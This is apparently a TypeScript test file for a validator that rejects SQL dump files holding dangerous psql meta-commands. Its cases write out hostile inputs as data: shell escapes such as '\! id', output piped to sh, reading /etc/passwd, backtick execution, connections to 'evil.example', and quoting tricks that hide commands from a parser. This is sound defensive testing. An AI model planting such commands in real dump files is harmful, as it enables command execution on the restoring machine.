import { mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterAll, describe, expect, it } from 'vitest'
import { checkPsqlCommands, knowsRestrict } from '../src/transfer/psql-commands.ts'

const dir = mkdtempSync(join(tmpdir(), 'pichy-db-psql-'))
afterAll(() => rmSync(dir, { recursive: true, force: true }))

const check = (text: string) => {
  const path = join(dir, 'x.sql')
  writeFileSync(path, text)
  return checkPsqlCommands(path)
}

describe('checkPsqlCommands', () => {
  it('takes what pg_dump writes', async () => {
    const found = await check(`\\restrict aB3
SET standard_conforming_strings = on;
\\connect app
\\connect -reuse-previous=on "dbname='my app'"
CREATE FUNCTION f() RETURNS text AS $_$ select '\\! id' $_$ LANGUAGE sql;
COPY public.t (a, b) FROM stdin;
\\N\t\\\\! a \\n \\t b
C:\\\\x\tit's
\\.
INSERT INTO t VALUES ('C:\\', 'a ''\\! b'), (E'it\\'s \\\\', '
\\! in a string');
/* \\! /* nested */ \\! */ -- \\! id
select "a\\b" from t where x = $1;
\\unrestrict aB3
`)
    expect([...found]).toEqual(['restrict', 'connect', 'unrestrict'])
    expect([...(await check('\\set ON_ERROR_STOP on\n\\echo loading\n\\encoding UTF8\nselect 1;'))]).toHaveLength(3)
  })

  it('takes an old dump whose strings have backslash escapes', async () => {
    const found = await check(
      "SET standard_conforming_strings = off;\nINSERT INTO t VALUES ('it\\'s \\\\ fine');\n\\connect app\n",
    )
    expect([...found]).toEqual(['connect'])
  })

  // With backslash escapes this is one open string. Without them the string ends before the command.
  const hidden = "select '\\'; \\! id\n--'"

  it.each([
    ['a shell command', 'create table x(i int);\n\\! id > pwned.txt\n', 'line 2'],
    ['a command after SQL on the same line', 'select 1 \\! id', 'line 1'],
    ['output into a program', 'select 1\n\\g | sh', 'line 2'],
    ['results run as SQL', "select 'drop table x' \\gexec", 'line 1'],
    ['a copy from a program', "\\copy t from program 'id'", 'line 1'],
    ['another file', '\\i /etc/passwd', 'line 1'],
    ['backticks', '\\set x `id`', 'line 1'],
    ['backticks in connect', '\\connect `id`', 'line 1'],
    ['a second command after a harmless one', '\\echo hi \\! id', 'line 1'],
    ['a connection to another server', '\\connect app me evil.example 5432', 'line 1'],
    ['a connection string', '\\connect "host=evil.example dbname=app"', 'line 1'],
    ['a string that only looks open', "select E'a\\\\' \\! id", 'line 1'],
    ['a string that continues an escaped one', "select E'a'\n'\\'' \\! id '", 'line 2'],
    ['strings with escapes switched on', "set standard_conforming_strings = off;\nselect '\\'' \\! id '", 'line 2'],
    ['data of a COPY that may fail', 'copy nope from stdin;\n\\! id\n\\.\n', 'line 2'],
    ['a comment with a line separator', "-- \u2028'\n\\! id\n'", 'line 2'],
    ['a comment that ends at a return', '-- x\r\\! id', 'line 1'],
    ['a comment that names the setting', `-- standard_conforming_strings\n\\echo hi\n${hidden}`, 'line 3'],
    ['the setting in a comment', `/*\nset standard_conforming_strings = off;\n*/\n${hidden}`, 'line 4'],
    ['the setting in a string', `select '\nset standard_conforming_strings = off;\n';\n${hidden}`, 'line 4'],
    [
      'escapes switched off again',
      `set standard_conforming_strings = off;\nset standard_conforming_strings = on;\n${hidden}`,
      'line 3',
    ],
    ['a long dollar quote', `select $${'a'.repeat(300)}$ ' $${'a'.repeat(300)}$ \\! id '`, 'line 1'],
    ['a string that names COPY', "select 'x';select ' copy t from stdin';\n\\! id", 'line 2'],
  ])('refuses %s', async (_name, text, line) => {
    await expect(check(text)).rejects.toThrow(line)
  })
})

it('knowsRestrict', () => {
  expect(knowsRestrict('psql (PostgreSQL) 17.6 (Homebrew)')).toBe(true)
  expect(knowsRestrict('psql (PostgreSQL) 17.5')).toBe(false)
  expect(knowsRestrict('psql (PostgreSQL) 16.10 (Ubuntu 16.10-1.pgdg24.04+1)')).toBe(true)
  expect(knowsRestrict('psql (PostgreSQL) 18.1')).toBe(true)
  expect(knowsRestrict('psql (PostgreSQL) 12.22')).toBe(false)
})
